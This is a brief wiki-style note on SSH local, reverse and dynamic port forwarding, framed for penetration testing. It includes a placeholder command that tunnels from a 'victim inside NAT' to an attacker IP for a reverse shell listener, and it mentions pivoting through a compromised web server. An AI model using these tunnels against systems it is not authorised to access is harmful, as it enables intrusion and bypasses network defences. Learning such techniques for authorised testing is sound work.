## Goals
* Bi-directional communications

## Local port forwarding
Access to local-PC-port, then being forward to tunnel-gateway-port of tunnel-gateway. Then to <remote target port> of <remote target>
* In restricted PC: `ssh <tunnel-gateway> -p <tunnel-gateway-port> -L <local PC port>:<remote target host>:<remote target port>`
* Then access `localhost` with port `<local PC port>`

## Remote / Reverse port forwarding.
For reverse shell listenner
* Victim inside NAT: `ssh <remote-attacker-ip> -R <remote-attacker-port>:<local-victim-host>:<local-victim-port>`
* Attacker outside NAT: `nc 127.0.0.1 remote-attacker-port`

## Dynamic port forwarding
To tunnel all incoming traffic to any host in the DMZ network, through the compromised web server.
* `ssh -D <local proxy port> -p <remote port> <target>`
* Need [proxy chains](https://github.com/lethanhtung01011980/Notes/wiki/Proxychains)

For Windows victim:
* https://www.digitalocean.com/community/tutorials/how-to-route-web-traffic-securely-without-a-vpn-using-a-socks-tunnel